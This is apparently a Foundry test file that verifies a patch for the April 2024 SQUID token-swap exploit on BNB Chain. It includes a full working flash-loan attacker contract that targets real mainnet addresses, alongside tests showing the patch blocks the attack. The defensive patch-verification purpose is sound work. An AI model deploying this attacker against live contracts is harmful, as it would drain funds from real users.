// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SQUID (Apr 2024) SquidTokenSwap exploit.
//
// The fix (patch/fix.diff): sellSwappedTokens() gets the contract's existing
// `onlyOwner` modifier, so an outsider can no longer make SquidTokenSwap sell its
// SQUID V1 and buy-and-burn SQUID V2 inside the outsider's own (flash-loaned)
// transaction. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-SQUID_exp --match-path test/SQUID_patch.sol -vv

interface ITokenP {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
}

interface ISquidSwapP {
    function swapTokens(uint256 amount) external;
    function sellSwappedTokens(uint256 sellOption) external;
    function owner() external view returns (address);
    function totalSwapped() external view returns (uint256);
    function totalSwappedToSell() external view returns (uint256);
}

interface IFlashPoolP {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouterP {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        address to,
        uint256 deadline
    ) external;
}

ITokenP constant WBNB = ITokenP(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
ITokenP constant SQUID_1 = ITokenP(0x87230146E138d3F296a9a77e497A2A83012e9Bc5);
ITokenP constant SQUID_2 = ITokenP(0xFAfb7581a65A1f554616Bf780fC8a8aCd2Ab8c9b);
ISquidSwapP constant SQUID_SWAP = ISquidSwapP(0xd309f0Fd5C3b90ecFb7024eDe7D329d9582492c5);
IFlashPoolP constant POOL = IFlashPoolP(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
IRouterP constant ROUTER = IRouterP(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DEAD = 0x000000000000000000000000000000000000dEaD;

/// The DeFiHackLabs attack from test/SQUID_exp.sol (inline in ContractTest there), moved
/// into its own contract so it can run against both versions. Same calls, same amounts.
contract SQUIDAttacker {
    uint256 borrow_amount;

    function run() external {
        borrow_amount = 10_000 ether;
        POOL.flash(address(this), 0, borrow_amount, "");
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes memory) public {
        swap_token_to_token(address(WBNB), address(SQUID_1), 7000 ether);
        SQUID_1.approve(address(SQUID_SWAP), SQUID_1.balanceOf(address(this)));
        SQUID_SWAP.swapTokens(SQUID_1.balanceOf(address(this)));
        swap_token_to_token(address(WBNB), address(SQUID_2), 3000 ether);
        uint256 i = 0;
        uint256 j = 0;
        while (i < 8000) {
            try SQUID_SWAP.sellSwappedTokens(0) {}
            catch {
                break;
            }
            i++;
        }

        while (j < 4) {
            swap_token_to_token(address(SQUID_2), address(WBNB), SQUID_2.balanceOf(address(this)));
            swap_token_to_token(address(WBNB), address(SQUID_1), 7000 ether);
            SQUID_1.approve(address(SQUID_SWAP), SQUID_1.balanceOf(address(this)));
            SQUID_SWAP.swapTokens(SQUID_1.balanceOf(address(this)));
            swap_token_to_token(address(WBNB), address(SQUID_2), 3000 ether);
            while (i < 8000) {
                try SQUID_SWAP.sellSwappedTokens(0) {}
                catch {
                    break;
                }
                i++;
            }
            j++;
        }
        swap_token_to_token(address(SQUID_2), address(WBNB), SQUID_2.balanceOf(address(this)));
        WBNB.transfer(address(POOL), borrow_amount + fee1);
    }

    function swap_token_to_token(address a, address b, uint256 amount) internal {
        ITokenP(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract SQUIDPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd309f0fd5c3b90ecfb7024ede7d329d9582492c5.hex";
    // SquidTokenSwap.owner() as read from BSC (latest block). The fork snapshot does not
    // hold Ownable's slot 0 (the attack never reads it), so the owner test writes it.
    address constant SWAP_OWNER = 0xff00d2D6210a537B517138389C29c8A6bb56DaD7;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_672_969);
        vm.label(address(SQUID_SWAP), "SquidTokenSwap");
        vm.label(address(SQUID_1), "SQUID_V1");
        vm.label(address(SQUID_2), "SQUID_V2");
    }

    function _applyPatch() internal {
        vm.etch(address(SQUID_SWAP), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (SQUIDAttacker a) {
        a = new SQUIDAttacker{salt: bytes32(uint256(0x5155))}();
    }

    /// Control: on the original code the attack nets ~147.56 WBNB and drains the
    /// contract's SQUID V2 inventory.
    function test_vulnerable_attackerProfits() public {
        uint256 v2Before = SQUID_2.balanceOf(address(SQUID_SWAP));
        SQUIDAttacker a = _deployAttacker();
        a.run();
        uint256 v2After = SQUID_2.balanceOf(address(SQUID_SWAP));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("vulnerable: SquidTokenSwap V2 before", v2Before, 18);
        emit log_named_decimal_uint("vulnerable: SquidTokenSwap V2 after", v2After, 18);
        assertGt(WBNB.balanceOf(address(a)), 147 ether, "vulnerable contract should be exploited");
        assertLt(v2After, v2Before, "V2 inventory handed out");
    }

    /// Patched: the same attack reverts as a whole; the contract and the attacker are
    /// left exactly as before.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 v1Before = SQUID_1.balanceOf(address(SQUID_SWAP));
        uint256 v2Before = SQUID_2.balanceOf(address(SQUID_SWAP));
        uint256 toSellBefore = SQUID_SWAP.totalSwappedToSell();
        SQUIDAttacker a = _deployAttacker();

        vm.expectRevert(bytes("TransferHelper: TRANSFER_FROM_FAILED"));
        a.run();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("patched: SquidTokenSwap V2", SQUID_2.balanceOf(address(SQUID_SWAP)), 18);
        assertEq(WBNB.balanceOf(address(a)), 0, "attacker must not profit");
        assertEq(SQUID_2.balanceOf(address(SQUID_SWAP)), v2Before, "V2 inventory intact");
        assertEq(SQUID_1.balanceOf(address(SQUID_SWAP)), v1Before, "V1 holdings intact");
        assertEq(SQUID_SWAP.totalSwappedToSell(), toSellBefore, "sell counter unchanged");
    }

    /// Patched: holders can still migrate V1 -> V2 1:1, outsiders cannot trigger the
    /// sell, and the owner's sell-and-burn still works.
    function test_patched_migrationAndOwnerSellStillWork() public {
        _applyPatch();
        vm.store(address(SQUID_SWAP), bytes32(uint256(0)), bytes32(uint256(uint160(SWAP_OWNER))));
        assertEq(SQUID_SWAP.owner(), SWAP_OWNER);

        // An honest holder buys 1 WBNB of V1 and migrates it.
        address alice = makeAddr("alice");
        deal(address(WBNB), alice, 1 ether);
        vm.startPrank(alice);
        WBNB.approve(address(ROUTER), 1 ether);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SQUID_1);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1 ether, 0, path, alice, block.timestamp);
        uint256 v1 = SQUID_1.balanceOf(alice);
        assertGt(v1, 0);
        uint256 toSellBefore = SQUID_SWAP.totalSwappedToSell();
        SQUID_1.approve(address(SQUID_SWAP), v1);
        SQUID_SWAP.swapTokens(v1);
        assertEq(SQUID_2.balanceOf(alice), v1, "1:1 migration still works");
        assertEq(SQUID_SWAP.totalSwappedToSell(), toSellBefore + v1);

        // Alice (any non-owner) can no longer trigger the contract's sell.
        vm.expectRevert(abi.encodeWithSignature("OwnableUnauthorizedAccount(address)", alice));
        SQUID_SWAP.sellSwappedTokens(1);
        vm.stopPrank();

        // The owner can: it sells up to 100,000 V1 and burns the V2 it buys.
        uint256 deadBefore = SQUID_2.balanceOf(DEAD);
        uint256 toSell = SQUID_SWAP.totalSwappedToSell();
        uint256 expectedSell = toSell > 100_000 ether ? 100_000 ether : toSell;
        vm.prank(SWAP_OWNER);
        SQUID_SWAP.sellSwappedTokens(1);
        assertEq(SQUID_SWAP.totalSwappedToSell(), toSell - expectedSell, "sell counter reduced");
        assertGt(SQUID_2.balanceOf(DEAD), deadBefore, "bought V2 burned to dead");
        emit log_named_decimal_uint("owner sell: V1 sold", expectedSell, 18);
        emit log_named_decimal_uint("owner sell: V2 burned", SQUID_2.balanceOf(DEAD) - deadBefore, 18);
    }
}
